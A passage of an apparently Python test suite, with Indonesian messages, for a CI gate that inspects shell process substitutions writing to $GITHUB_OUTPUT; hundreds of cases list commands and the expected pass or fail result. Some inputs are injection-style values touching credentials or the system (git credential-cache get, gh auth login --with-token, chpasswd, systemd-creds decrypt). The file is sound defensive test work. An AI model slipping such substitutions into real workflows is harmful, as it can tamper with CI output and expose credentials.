                        'uclampset -m 0 cat: gerbang gagal (Audit 1254)', False)

    skenario_substitusi(tmp, 'sub477',
                        '> >(choom -n 0 -- cat; cat >> "$GITHUB_OUTPUT")',
                        'choom -n 0 -- cat: gerbang gagal (Audit 1255)', False)

    skenario_substitusi(tmp, 'sub478',
                        '> >(xvfb-run -a cat; cat >> "$GITHUB_OUTPUT")',
                        'xvfb-run -a cat: gerbang gagal (Audit 1256)', False)

    skenario_substitusi(tmp, 'sub479',
                        '> >(iptables-nft-restore; cat >> "$GITHUB_OUTPUT")',
                        'iptables-nft-restore: gerbang gagal (Audit 1257)', False)

    skenario_substitusi(tmp, 'sub480',
                        '> >(ebtables-restore; cat >> "$GITHUB_OUTPUT")',
                        'ebtables-restore: gerbang gagal (Audit 1257)', False)

    skenario_substitusi(tmp, 'sub481',
                        '> >(pdfinfo -; cat >> "$GITHUB_OUTPUT")',
                        'pdfinfo -: gerbang gagal (Audit 1258)', False)

    skenario_substitusi(tmp, 'sub482',
                        '> >(pdftops - -; cat >> "$GITHUB_OUTPUT")',
                        'pdftops - -: gerbang gagal (Audit 1258)', False)

    skenario_substitusi(tmp, 'sub483',
                        '> >(gm identify -; cat >> "$GITHUB_OUTPUT")',
                        'gm identify -: gerbang gagal (Audit 1259)', False)

    skenario_substitusi(tmp, 'sub484',
                        '> >(chardetect; cat >> "$GITHUB_OUTPUT")',
                        'chardetect: gerbang gagal (Audit 1260)', False)

    skenario_substitusi(tmp, 'sub485',
                        '> >(git cat-file --batch-check=%(objectname); cat >> "$GITHUB_OUTPUT")',
                        'git cat-file --batch-check=%(objectname): gerbang gagal (Audit 1261)', False)

    skenario_substitusi(tmp, 'sub486',
                        '> >(git apply --build-fake-ancestor idx; cat >> "$GITHUB_OUTPUT")',
                        'git apply --build-fake-ancestor idx: gerbang gagal (Audit 1262)', False)

    skenario_substitusi(tmp, 'sub487',
                        '> >(iconv --usage; cat >> "$GITHUB_OUTPUT")',
                        'iconv --usage: gerbang lolos (Audit 1263)', True)

    skenario_substitusi(tmp, 'sub488',
                        '> >(wc --total berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'wc --total berkas.txt: gerbang lolos (Audit 1264)', True)

    skenario_substitusi(tmp, 'sub489',
                        '> >(numfmt --grouping 123; cat >> "$GITHUB_OUTPUT")',
                        'numfmt --grouping 123: gerbang lolos (Audit 1265)', True)

    skenario_substitusi(tmp, 'sub490',
                        '> >(git cat-file --batch-all-objects --batch; cat >> "$GITHUB_OUTPUT")',
                        'git cat-file --batch-all-objects --batch: gerbang lolos (Audit 1266)', True)

    skenario_substitusi(tmp, 'sub491',
                        '> >(git commit --pathspec-from-file=-; cat >> "$GITHUB_OUTPUT")',
                        'git commit --pathspec-from-file=-: gerbang gagal (Audit 1268)', False)

    skenario_substitusi(tmp, 'sub492',
                        '> >(git add --chmod --pathspec-from-file=-; cat >> "$GITHUB_OUTPUT")',
                        'git add --chmod --pathspec-from-file=-: gerbang lolos (Audit 1269)', True)

    skenario_substitusi(tmp, 'sub493',
                        '> >(git check-mailmap --stdin \'A <a@b.c>\'; cat >> "$GITHUB_OUTPUT")',
                        "git check-mailmap --stdin 'A <a@b.c>': gerbang gagal (Audit 1270)", False)

    skenario_substitusi(tmp, 'sub494',
                        '> >(git credential-cache --timeout 300 get; cat >> "$GITHUB_OUTPUT")',
                        'git credential-cache --timeout 300 get: gerbang gagal (Audit 1271)', False)

    skenario_substitusi(tmp, 'sub495',
                        '> >(git shortlog --since yesterday; cat >> "$GITHUB_OUTPUT")',
                        'git shortlog --since yesterday: gerbang gagal (Audit 1272)', False)

    skenario_substitusi(tmp, 'sub496',
                        '> >(git am --whitespace fix; cat >> "$GITHUB_OUTPUT")',
                        'git am --whitespace fix: gerbang gagal (Audit 1273)', False)

    skenario_substitusi(tmp, 'sub497',
                        '> >(git notes add -fF- HEAD; cat >> "$GITHUB_OUTPUT")',
                        'git notes add -fF- HEAD: gerbang gagal (Audit 1274)', False)

    skenario_substitusi(tmp, 'sub498',
                        '> >(patch -f --help; cat >> "$GITHUB_OUTPUT")',
                        'patch -f --help: gerbang lolos (Audit 1275)', True)

    skenario_substitusi(tmp, 'sub499',
                        '> >(iconv -o --usage; cat >> "$GITHUB_OUTPUT")',
                        'iconv -o --usage: gerbang gagal (Audit 1276)', False)

    skenario_substitusi(tmp, 'sub500',
                        '> >(prlimit -p=999999 cat; cat >> "$GITHUB_OUTPUT")',
                        'prlimit -p=999999 cat: gerbang lolos (Audit 1277)', True)

    skenario_substitusi(tmp, 'sub501',
                        '> >(openssl x509 -in /dev/stdin -in /dev/null; cat >> "$GITHUB_OUTPUT")',
                        'openssl x509 -in /dev/stdin -in /dev/null: gerbang lolos (Audit 1278)', True)

    skenario_substitusi(tmp, 'sub502',
                        '> >(file -f /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'file -f /dev/stdin: gerbang gagal (Audit 1279)', False)

    skenario_substitusi(tmp, 'sub503',
                        '> >(date -Rf-; cat >> "$GITHUB_OUTPUT")',
                        'date -Rf-: gerbang gagal (Audit 1280)', False)

    skenario_substitusi(tmp, 'sub504',
                        '> >(sysctl -f -; cat >> "$GITHUB_OUTPUT")',
                        'sysctl -f -: gerbang gagal (Audit 1281)', False)

    skenario_substitusi(tmp, 'sub505',
                        '> >(sdiff -W - target.txt; cat >> "$GITHUB_OUTPUT")',
                        'sdiff -W - target.txt: gerbang gagal (Audit 1282)', False)

    skenario_substitusi(tmp, 'sub506',
                        '> >(pdfinfo -enc UTF-8 -; cat >> "$GITHUB_OUTPUT")',
                        'pdfinfo -enc UTF-8 -: gerbang gagal (Audit 1283)', False)

    skenario_substitusi(tmp, 'sub507',
                        '> >(gm identify -format - /tmp/p81.png; cat >> "$GITHUB_OUTPUT")',
                        'gm identify -format - /tmp/p81.png: gerbang lolos (Audit 1284)', True)

    skenario_substitusi(tmp, 'sub508',
                        '> >(gm convert - -; cat >> "$GITHUB_OUTPUT")',
                        'gm convert - -: gerbang gagal (Audit 1285)', False)

    skenario_substitusi(tmp, 'sub509',
                        '> >(pr --separator - berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'pr --separator - berkas.txt: gerbang gagal (Audit 1286)', False)

    skenario_substitusi(tmp, 'sub510',
                        '> >(json_pp -t json; cat >> "$GITHUB_OUTPUT")',
                        'json_pp -t json: gerbang gagal (Audit 1287)', False)

    skenario_substitusi(tmp, 'sub511',
                        '> >(uconv -b 4096 -f UTF-8 -t UTF-8; cat >> "$GITHUB_OUTPUT")',
                        'uconv -b 4096 -f UTF-8 -t UTF-8: gerbang gagal (Audit 1288)', False)

    skenario_substitusi(tmp, 'sub512',
                        '> >(piconv -S scheme -f utf8 -t utf8; cat >> "$GITHUB_OUTPUT")',
                        'piconv -S scheme -f utf8 -t utf8: gerbang gagal (Audit 1289)', False)

    skenario_substitusi(tmp, 'sub513',
                        '> >(pod2text -e utf8; cat >> "$GITHUB_OUTPUT")',
                        'pod2text -e utf8: gerbang gagal (Audit 1290)', False)

    skenario_substitusi(tmp, 'sub514',
                        '> >(shasum -a 256; cat >> "$GITHUB_OUTPUT")',
                        'shasum -a 256: gerbang gagal (Audit 1291)', False)

    skenario_substitusi(tmp, 'sub515',
                        '> >(xzcat --block-size 1MiB; cat >> "$GITHUB_OUTPUT")',
                        'xzcat --block-size 1MiB: gerbang gagal (Audit 1292)', False)

    skenario_substitusi(tmp, 'sub516',
                        '> >(iptables-nft-restore -W 1000; cat >> "$GITHUB_OUTPUT")',
                        'iptables-nft-restore -W 1000: gerbang gagal (Audit 1293)', False)

    skenario_substitusi(tmp, 'sub517',
                        '> >(numfmt --round up; cat >> "$GITHUB_OUTPUT")',
                        'numfmt --round up: gerbang gagal (Audit 1294)', False)

    skenario_substitusi(tmp, 'sub518',
                        '> >(uclampset -M 0 cat; cat >> "$GITHUB_OUTPUT")',
                        'uclampset -M 0 cat: gerbang gagal (Audit 1295)', False)

    skenario_substitusi(tmp, 'sub519',
                        '> >(choom -p 999999 cat; cat >> "$GITHUB_OUTPUT")',
                        'choom -p 999999 cat: gerbang lolos (Audit 1296)', True)

    skenario_substitusi(tmp, 'sub520',
                        '> >(xvfb-run -p MIT-MAGIC-COOKIE-1 cat; cat >> "$GITHUB_OUTPUT")',
                        'xvfb-run -p MIT-MAGIC-COOKIE-1 cat: gerbang gagal (Audit 1297)', False)

    skenario_substitusi(tmp, 'sub521',
                        '> >(linux64 --list cat; cat >> "$GITHUB_OUTPUT")',
                        'linux64 --list cat: gerbang lolos (Audit 1298)', True)

    skenario_substitusi(tmp, 'sub522',
                        '> >(nodejs -r fs; cat >> "$GITHUB_OUTPUT")',
                        'nodejs -r fs: gerbang gagal (Audit 1299)', False)

    skenario_substitusi(tmp, 'sub523',
                        '> >(gmake -f /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'gmake -f /dev/stdin: gerbang gagal (Audit 1300)', False)

    skenario_substitusi(tmp, 'sub524',
                        '> >(perl5.38.2; cat >> "$GITHUB_OUTPUT")',
                        'perl5.38.2: gerbang gagal (Audit 1301)', False)

    skenario_substitusi(tmp, 'sub525',
                        '> >(cpp; cat >> "$GITHUB_OUTPUT")',
                        'cpp: gerbang gagal (Audit 1302)', False)

    skenario_substitusi(tmp, 'sub3232',
                        '> >(cpp --sysroot /opt; cat >> "$GITHUB_OUTPUT")',
                        'cpp --sysroot /opt tanpa berkas baca stdin: gerbang gagal (Audit 3232)', False)

    skenario_substitusi(tmp, 'sub3232b',
                        '> >(cpp -isystem /usr/include; cat >> "$GITHUB_OUTPUT")',
                        'cpp -isystem tanpa berkas baca stdin: gerbang gagal (Audit 3232)', False)

    skenario_substitusi(tmp, 'sub3232c',
                        '> >(cpp --sysroot - foo.c; cat >> "$GITHUB_OUTPUT")',
                        "'-' nilai --sysroot cpp bukan stdin: gerbang lolos (Audit 3232)", True)

    skenario_substitusi(tmp, 'sub3232d',
                        '> >(cpp --sysroot; cat >> "$GITHUB_OUTPUT")',
                        'cpp --sysroot menggantung: galat: gerbang lolos (Audit 3232)', True)

    skenario_substitusi(tmp, 'sub526',
                        '> >(gcc -x c -E -; cat >> "$GITHUB_OUTPUT")',
                        'gcc -x c -E -: gerbang gagal (Audit 1303)', False)

    skenario_substitusi(tmp, 'sub3230',
                        '> >(gcc -E; cat >> "$GITHUB_OUTPUT")',
                        'gcc -E tanpa operand: galat no input files: gerbang lolos (Audit 3230)', True)

    skenario_substitusi(tmp, 'sub3230b',
                        '> >(gcc -E -o out; cat >> "$GITHUB_OUTPUT")',
                        'gcc -E -o tanpa berkas masukan: galat: gerbang lolos (Audit 3230)', True)

    skenario_substitusi(tmp, 'sub3230c',
                        '> >(g++ -E; cat >> "$GITHUB_OUTPUT")',
                        'g++ -E tanpa operand: galat: gerbang lolos (Audit 3230)', True)

    skenario_substitusi(tmp, 'sub3230d',
                        '> >(cc -E; cat >> "$GITHUB_OUTPUT")',
                        'cc -E tanpa operand: galat: gerbang lolos (Audit 3230)', True)

    skenario_substitusi(tmp, 'sub3231',
                        '> >(gcc --sysroot - file.c; cat >> "$GITHUB_OUTPUT")',
                        "'-' nilai --sysroot gcc bukan stdin: gerbang lolos (Audit 3231)", True)

    skenario_substitusi(tmp, 'sub3231b',
                        '> >(gcc -isystem - file.c; cat >> "$GITHUB_OUTPUT")',
                        "'-' nilai -isystem gcc bukan stdin: gerbang lolos (Audit 3231)", True)

    skenario_substitusi(tmp, 'sub3231c',
                        '> >(gcc --sysroot /opt -E; cat >> "$GITHUB_OUTPUT")',
                        'gcc --sysroot /opt -E: galat no input files: gerbang lolos (Audit 3231)', True)

    skenario_substitusi(tmp, 'sub3231d',
                        '> >(gcc --target - file.c; cat >> "$GITHUB_OUTPUT")',
                        "'-' sesudah --target gcc adalah masukan stdin: gerbang gagal (Audit 3231)", False)

    skenario_substitusi(tmp, 'sub3231e',
                        '> >(gcc --sysroot /opt -; cat >> "$GITHUB_OUTPUT")',
                        'gcc --sysroot /opt -: stdin dibaca: gerbang gagal (Audit 3231)', False)

    skenario_substitusi(tmp, 'sub527',
                        '> >(as -o out -; cat >> "$GITHUB_OUTPUT")',
                        'as -o out -: gerbang gagal (Audit 1304)', False)

    skenario_substitusi(tmp, 'sub528',
                        '> >(zcmp - -; cat >> "$GITHUB_OUTPUT")',
                        'zcmp - -: gerbang gagal (Audit 1305)', False)

    skenario_substitusi(tmp, 'sub529',
                        '> >(zegrep UTUH; cat >> "$GITHUB_OUTPUT")',
                        'zegrep UTUH: gerbang gagal (Audit 1306)', False)

    skenario_substitusi(tmp, 'sub530',
                        '> >(bzegrep UTUH; cat >> "$GITHUB_OUTPUT")',
                        'bzegrep UTUH: gerbang gagal (Audit 1307)', False)

    skenario_substitusi(tmp, 'sub531',
                        '> >(xzcmp - -; cat >> "$GITHUB_OUTPUT")',
                        'xzcmp - -: gerbang gagal (Audit 1308)', False)

    skenario_substitusi(tmp, 'sub532',
                        '> >(lzcmp - -; cat >> "$GITHUB_OUTPUT")',
                        'lzcmp - -: gerbang gagal (Audit 1309)', False)

    skenario_substitusi(tmp, 'sub533',
                        '> >(uncompress; cat >> "$GITHUB_OUTPUT")',
                        'uncompress: gerbang gagal (Audit 1310)', False)

    skenario_substitusi(tmp, 'sub534',
                        '> >(cmp berkas -; cat >> "$GITHUB_OUTPUT")',
                        'cmp berkas -: gerbang gagal (Audit 1311)', False)

    skenario_substitusi(tmp, 'sub535',
                        '> >(ptar -t -f -; cat >> "$GITHUB_OUTPUT")',
                        'ptar -t -f -: gerbang gagal (Audit 1312)', False)

    skenario_substitusi(tmp, 'sub536',
                        '> >(streamzip; cat >> "$GITHUB_OUTPUT")',
                        'streamzip: gerbang gagal (Audit 1313)', False)

    skenario_substitusi(tmp, 'sub537',
                        '> >(zless; cat >> "$GITHUB_OUTPUT")',
                        'zless: gerbang gagal (Audit 1314)', False)

    skenario_substitusi(tmp, 'sub538',
                        '> >(sensible-pager; cat >> "$GITHUB_OUTPUT")',
                        'sensible-pager: gerbang gagal (Audit 1315)', False)

    skenario_substitusi(tmp, 'sub539',
                        '> >(vim.tiny -n; cat >> "$GITHUB_OUTPUT")',
                        'vim.tiny -n: gerbang gagal (Audit 1316)', False)

    skenario_substitusi(tmp, 'sub540',
                        '> >(script -qec cat /dev/null; cat >> "$GITHUB_OUTPUT")',
                        'script -qec cat /dev/null: gerbang gagal (Audit 1317)', False)

    skenario_substitusi(tmp, 'sub541',
                        '> >(i386 cat; cat >> "$GITHUB_OUTPUT")',
                        'i386 cat: gerbang gagal (Audit 1318)', False)

    skenario_substitusi(tmp, 'sub542',
                        '> >(systemd-run --scope --quiet cat; cat >> "$GITHUB_OUTPUT")',
                        'systemd-run --scope --quiet cat: gerbang gagal (Audit 1319)', False)

    skenario_substitusi(tmp, 'sub543',
                        '> >(tmux load-buffer -; cat >> "$GITHUB_OUTPUT")',
                        'tmux load-buffer -: gerbang gagal (Audit 1320)', False)

    skenario_substitusi(tmp, 'sub544',
                        '> >(systemd-sysusers --root=/tmp -; cat >> "$GITHUB_OUTPUT")',
                        'systemd-sysusers --root=/tmp -: gerbang gagal (Audit 1321)', False)

    skenario_substitusi(tmp, 'sub545',
                        '> >(systemd-tmpfiles --root=/tmp --create -; cat >> "$GITHUB_OUTPUT")',
                        'systemd-tmpfiles --root=/tmp --create -: gerbang gagal (Audit 1322)', False)

    skenario_substitusi(tmp, 'sub546',
                        '> >(systemd-creds encrypt --name=uji - out; cat >> "$GITHUB_OUTPUT")',
                        'systemd-creds encrypt --name=uji - out: gerbang gagal (Audit 1323)', False)

    skenario_substitusi(tmp, 'sub3234',
                        '> >(systemd-creds decrypt -; cat >> "$GITHUB_OUTPUT")',
                        'systemd-creds decrypt - membaca stdin: gerbang gagal (Audit 3234)', False)

    skenario_substitusi(tmp, 'sub3234b',
                        '> >(systemd-creds decrypt - out; cat >> "$GITHUB_OUTPUT")',
                        'systemd-creds decrypt - out: gerbang gagal (Audit 3234)', False)

    skenario_substitusi(tmp, 'sub3234c',
                        '> >(systemd-creds decrypt --name=uji -; cat >> "$GITHUB_OUTPUT")',
                        'systemd-creds decrypt --name - : gerbang gagal (Audit 3234)', False)

    skenario_substitusi(tmp, 'sub3234d',
                        '> >(systemd-creds decrypt foo.cred; cat >> "$GITHUB_OUTPUT")',
                        'systemd-creds decrypt berkas: gerbang lolos (Audit 3234)', True)

    skenario_substitusi(tmp, 'sub3234e',
                        '> >(systemd-creds decrypt foo.cred -; cat >> "$GITHUB_OUTPUT")',
                        "'-' output decrypt bukan stdin: gerbang lolos (Audit 3234)", True)

    skenario_substitusi(tmp, 'sub3234f',
                        '> >(systemd-creds decrypt --transcode base64 -; cat >> "$GITHUB_OUTPUT")',
                        'systemd-creds decrypt --transcode -: gerbang gagal (Audit 3234)', False)

    skenario_substitusi(tmp, 'sub547',
                        '> >(debconf-set-selections --checkonly; cat >> "$GITHUB_OUTPUT")',
                        'debconf-set-selections --checkonly: gerbang gagal (Audit 1324)', False)

    skenario_substitusi(tmp, 'sub548',
                        '> >(debconf-communicate paketuji; cat >> "$GITHUB_OUTPUT")',
                        'debconf-communicate paketuji: gerbang gagal (Audit 1325)', False)

    skenario_substitusi(tmp, 'sub549',
                        '> >(dpkg-deb --contents -; cat >> "$GITHUB_OUTPUT")',
                        'dpkg-deb --contents -: gerbang gagal (Audit 1326)', False)

    skenario_substitusi(tmp, 'sub550',
                        '> >(dpkg-parsechangelog -l -; cat >> "$GITHUB_OUTPUT")',
                        'dpkg-parsechangelog -l -: gerbang gagal (Audit 1327)', False)

    skenario_substitusi(tmp, 'sub551',
                        '> >(cvtsudoers -f json; cat >> "$GITHUB_OUTPUT")',
                        'cvtsudoers -f json: gerbang gagal (Audit 1328)', False)

    skenario_substitusi(tmp, 'sub552',
                        '> >(tic -o out -; cat >> "$GITHUB_OUTPUT")',
                        'tic -o out -: gerbang gagal (Audit 1329)', False)

    skenario_substitusi(tmp, 'sub553',
                        '> >(lesskey -o out -; cat >> "$GITHUB_OUTPUT")',
                        'lesskey -o out -: gerbang gagal (Audit 1330)', False)

    skenario_substitusi(tmp, 'sub554',
                        '> >(xkbcomp -xkb - out; cat >> "$GITHUB_OUTPUT")',
                        'xkbcomp -xkb - out: gerbang gagal (Audit 1331)', False)

    skenario_substitusi(tmp, 'sub555',
                        '> >(wayland-scanner client-header /dev/stdin out; cat >> "$GITHUB_OUTPUT")',
                        'wayland-scanner client-header /dev/stdin out: gerbang gagal (Audit 1332)', False)

    skenario_substitusi(tmp, 'sub556',
                        '> >(localedef --prefix=/tmp -i - -f UTF-8 uji_XX; cat >> "$GITHUB_OUTPUT")',
                        'localedef --prefix=/tmp -i - -f UTF-8 uji_XX: gerbang gagal (Audit 1333)', False)

    skenario_substitusi(tmp, 'sub557',
                        '> >(glib-genmarshal -; cat >> "$GITHUB_OUTPUT")',
                        'glib-genmarshal -: gerbang gagal (Audit 1334)', False)

    skenario_substitusi(tmp, 'sub558',
                        '> >(genrb -d outdir -; cat >> "$GITHUB_OUTPUT")',
                        'genrb -d outdir -: gerbang gagal (Audit 1335)', False)

    skenario_substitusi(tmp, 'sub559',
                        '> >(pod2man; cat >> "$GITHUB_OUTPUT")',
                        'pod2man: gerbang gagal (Audit 1336)', False)

    skenario_substitusi(tmp, 'sub560',
                        '> >(splain; cat >> "$GITHUB_OUTPUT")',
                        'splain: gerbang gagal (Audit 1337)', False)

    skenario_substitusi(tmp, 'sub561',
                        '> >(instmodsh; cat >> "$GITHUB_OUTPUT")',
                        'instmodsh: gerbang gagal (Audit 1338)', False)

    skenario_substitusi(tmp, 'sub562',
                        '> >(pygettext3 -o out -; cat >> "$GITHUB_OUTPUT")',
                        'pygettext3 -o out -: gerbang gagal (Audit 1339)', False)

    skenario_substitusi(tmp, 'sub563',
                        '> >(nsupdate; cat >> "$GITHUB_OUTPUT")',
                        'nsupdate: gerbang gagal (Audit 1340)', False)

    skenario_substitusi(tmp, 'sub564',
                        '> >(ssh-keygen -L -f -; cat >> "$GITHUB_OUTPUT")',
                        'ssh-keygen -L -f -: gerbang gagal (Audit 1341)', False)

    skenario_substitusi(tmp, 'sub565',
                        '> >(tree --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree --fromfile: gerbang gagal (Audit 1342)', False)

    skenario_substitusi(tmp, 'sub566',
                        '> >(gio save tujuan; cat >> "$GITHUB_OUTPUT")',
                        'gio save tujuan: gerbang gagal (Audit 1343)', False)

    skenario_substitusi(tmp, 'sub567',
                        '> >(debugfs /tmp/citra.img; cat >> "$GITHUB_OUTPUT")',
                        'debugfs /tmp/citra.img: gerbang gagal (Audit 1344)', False)

    skenario_substitusi(tmp, 'sub568',
                        '> >(xauth -f berkas; cat >> "$GITHUB_OUTPUT")',
                        'xauth -f berkas: gerbang gagal (Audit 1345)', False)

    skenario_substitusi(tmp, 'sub569',
                        '> >(systemd-run --remain-after-exit --scope cat; cat >> "$GITHUB_OUTPUT")',
                        'systemd-run --remain-after-exit --scope cat: gerbang lolos (Audit 1347)', True)

    skenario_substitusi(tmp, 'sub570',
                        '> >(gm convert -append - gabung.png; cat >> "$GITHUB_OUTPUT")',
                        'gm convert -append - gabung.png: gerbang gagal (Audit 1348)', False)

    skenario_substitusi(tmp, 'sub571',
                        '> >(pr berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'pr berkas.txt -: gerbang gagal (Audit 1349)', False)

    skenario_substitusi(tmp, 'sub572',
                        '> >(make --file=/dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'make --file=/dev/stdin: gerbang gagal (Audit 1350)', False)

    skenario_substitusi(tmp, 'sub573',
                        '> >(aarch64-linux-gnu-gcc -x c -E -; cat >> "$GITHUB_OUTPUT")',
                        'aarch64-linux-gnu-gcc -x c -E -: gerbang gagal (Audit 1351)', False)

    skenario_substitusi(tmp, 'sub574',
                        '> >(as -o out.o; cat >> "$GITHUB_OUTPUT")',
                        'as -o out.o: gerbang gagal (Audit 1352)', False)

    skenario_substitusi(tmp, 'sub575',
                        '> >(ptar -t -f - -f arsip.tar; cat >> "$GITHUB_OUTPUT")',
                        'ptar -t -f - -f arsip.tar: gerbang lolos (Audit 1353)', True)

    skenario_substitusi(tmp, 'sub576',
                        '> >(tmux -S /tmp/sok load-buffer -; cat >> "$GITHUB_OUTPUT")',
                        'tmux -S /tmp/sok load-buffer -: gerbang gagal (Audit 1354)', False)

    skenario_substitusi(tmp, 'sub577',
                        '> >(localedef --prefix=/tmp -i- -f UTF-8 uji_XX; cat >> "$GITHUB_OUTPUT")',
                        'localedef --prefix=/tmp -i- -f UTF-8 uji_XX: gerbang gagal (Audit 1355)', False)

    skenario_substitusi(tmp, 'sub578',
                        '> >(tree -P --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree -P --fromfile: gerbang lolos (Audit 1356)', True)

    skenario_substitusi(tmp, 'sub579',
                        '> >(debugfs -Rstats citra.img; cat >> "$GITHUB_OUTPUT")',
                        'debugfs -Rstats citra.img: gerbang lolos (Audit 1357)', True)

    skenario_substitusi(tmp, 'sub580',
                        '> >(ffmpeg -i - -f null -; cat >> "$GITHUB_OUTPUT")',
                        'ffmpeg -i - -f null -: gerbang gagal (Audit 1358)', False)

    skenario_substitusi(tmp, 'sub581',
                        '> >(chpasswd; cat >> "$GITHUB_OUTPUT")',
                        'chpasswd: gerbang gagal (Audit 1359)', False)

    skenario_substitusi(tmp, 'sub582',
                        '> >(systemd-run --scope --on-clock-change cat; cat >> "$GITHUB_OUTPUT")',
                        'systemd-run --scope --on-clock-change cat: gerbang lolos (Audit 1364)', True)

    skenario_substitusi(tmp, 'sub583',
                        '> >(make --file=/dev/fd/0; cat >> "$GITHUB_OUTPUT")',
                        'make --file=/dev/fd/0: gerbang gagal (Audit 1365)', False)

    skenario_substitusi(tmp, 'sub584',
                        '> >(tmux -V load-buffer -; cat >> "$GITHUB_OUTPUT")',
                        'tmux -V load-buffer -: gerbang lolos (Audit 1366)', True)

    skenario_substitusi(tmp, 'sub585',
                        '> >(tree -- --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree -- --fromfile: gerbang lolos (Audit 1367)', True)

    skenario_substitusi(tmp, 'sub586',
                        '> >(tree -aP --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree -aP --fromfile: gerbang lolos (Audit 1368)', True)

    skenario_substitusi(tmp, 'sub587',
                        '> >(debugfs -wf perintah.txt citra.img; cat >> "$GITHUB_OUTPUT")',
                        'debugfs -wf perintah.txt citra.img: gerbang lolos (Audit 1369)', True)

    skenario_substitusi(tmp, 'sub588',
                        '> >(ffprobe berkas.mp4 pipe:; cat >> "$GITHUB_OUTPUT")',
                        'ffprobe berkas.mp4 pipe:: gerbang lolos (Audit 1370)', True)

    skenario_substitusi(tmp, 'sub589',
                        '> >(chpasswd berkasuji; cat >> "$GITHUB_OUTPUT")',
                        'chpasswd berkasuji: gerbang gagal (Audit 1371)', False)

    skenario_substitusi(tmp, 'sub590',
                        '> >(python3 -m sqlite3; cat >> "$GITHUB_OUTPUT")',
                        'python3 -m sqlite3: gerbang gagal (Audit 1372)', False)

    skenario_substitusi(tmp, 'sub591',
                        '> >(python3 -m tokenize; cat >> "$GITHUB_OUTPUT")',
                        'python3 -m tokenize: gerbang gagal (Audit 1373)', False)

    skenario_substitusi(tmp, 'sub592',
                        '> >(python3 -m code; cat >> "$GITHUB_OUTPUT")',
                        'python3 -m code: gerbang gagal (Audit 1374)', False)

    skenario_substitusi(tmp, 'sub593',
                        '> >(perl -d skrip.pl; cat >> "$GITHUB_OUTPUT")',
                        'perl -d skrip.pl: gerbang gagal (Audit 1375)', False)

    skenario_substitusi(tmp, 'sub594',
                        '> >(cpan; cat >> "$GITHUB_OUTPUT")',
                        'cpan: gerbang gagal (Audit 1376)', False)

    skenario_substitusi(tmp, 'sub595',
                        '> >(gh auth login --with-token; cat >> "$GITHUB_OUTPUT")',
                        'gh auth login --with-token: gerbang gagal (Audit 1377)', False)

    skenario_substitusi(tmp, 'sub596',
                        '> >(utmpdump; cat >> "$GITHUB_OUTPUT")',
                        'utmpdump: gerbang gagal (Audit 1378)', False)

    skenario_substitusi(tmp, 'sub597',
                        '> >(tree -Pa --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree -Pa --fromfile: gerbang lolos (Audit 1384)', True)

    skenario_substitusi(tmp, 'sub598',
                        '> >(tree -aPx --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree -aPx --fromfile: gerbang lolos (Audit 1384)', True)

    skenario_substitusi(tmp, 'sub599',
                        '> >(tree --gitfile --fromfile; cat >> "$GITHUB_OUTPUT")',
                        'tree --gitfile --fromfile: gerbang lolos (Audit 1385)', True)

    skenario_substitusi(tmp, 'sub600',
                        '> >(tmux -LV load-buffer -; cat >> "$GITHUB_OUTPUT")',
                        'tmux -LV load-buffer -: gerbang gagal (Audit 1386)', False)

    skenario_substitusi(tmp, 'sub601',
                        '> >(tmux -2V load-buffer -; cat >> "$GITHUB_OUTPUT")',
                        'tmux -2V load-buffer -: gerbang lolos (Audit 1387)', True)

    skenario_substitusi(tmp, 'sub602',
                        '> >(make -f/dev/fd/0; cat >> "$GITHUB_OUTPUT")',
                        'make -f/dev/fd/0: gerbang gagal (Audit 1388)', False)

    skenario_substitusi(tmp, 'sub603',
                        '> >(make -nf /dev/fd/0; cat >> "$GITHUB_OUTPUT")',
                        'make -nf /dev/fd/0: gerbang gagal (Audit 1389)', False)

    skenario_substitusi(tmp, 'sub604',
                        '> >(python3 -m sqlite3 -c select :memory:; cat >> "$GITHUB_OUTPUT")',
                        'python3 -m sqlite3 -c select :memory:: gerbang lolos (Audit 1390)', True)

    skenario_substitusi(tmp, 'sub605',
                        '> >(python3 -m sqlite3 --version; cat >> "$GITHUB_OUTPUT")',
                        'python3 -m sqlite3 --version: gerbang lolos (Audit 1390)', True)

    skenario_substitusi(tmp, 'sub606',
                        '> >(python3 -m gzip -; cat >> "$GITHUB_OUTPUT")',
                        'python3 -m gzip -: gerbang gagal (Audit 1391)', False)

    skenario_substitusi(tmp, 'sub607',
                        '> >(python3 -m json.tool -; cat >> "$GITHUB_OUTPUT")',
                        'python3 -m json.tool -: gerbang gagal (Audit 1391)', False)

    skenario_substitusi(tmp, 'sub608',
                        '> >(perl -Id skrip.pl; cat >> "$GITHUB_OUTPUT")',
                        'perl -Id skrip.pl: gerbang lolos (Audit 1392)', True)

    skenario_substitusi(tmp, 'sub609',
                        '> >(perl -mdiagnostics skrip.pl; cat >> "$GITHUB_OUTPUT")',
                        'perl -mdiagnostics skrip.pl: gerbang lolos (Audit 1392)', True)

    skenario_substitusi(tmp, 'sub610',
                        '> >(ffprobe -i berkas.mp4 -i pipe:; cat >> "$GITHUB_OUTPUT")',
                        'ffprobe -i berkas.mp4 -i pipe:: gerbang lolos (Audit 1393)', True)

    skenario_substitusi(tmp, 'sub611',
                        '> >(debugfs -z -f citra.img; cat >> "$GITHUB_OUTPUT")',
                        'debugfs -z -f citra.img: gerbang gagal (Audit 1394)', False)

    skenario_substitusi(tmp, 'sub612',
                        '> >(debugfs -zf citra.img; cat >> "$GITHUB_OUTPUT")',
                        'debugfs -zf citra.img: gerbang gagal (Audit 1394)', False)

    skenario_substitusi(tmp, 'sub613',
                        '> >(gh --hostname contoh.invalid auth login --with-token; cat >> "$GITHUB_OUTPUT")',
                        'gh --hostname contoh.invalid auth login --with-token: gerbang gagal (Audit 1395)', False)

    skenario_substitusi(tmp, 'sub614',
                        '> >(/bin/cat; cat >> "$GITHUB_OUTPUT")',
                        '/bin/cat: gerbang gagal (Audit 1396)', False)

    skenario_substitusi(tmp, 'sub615',
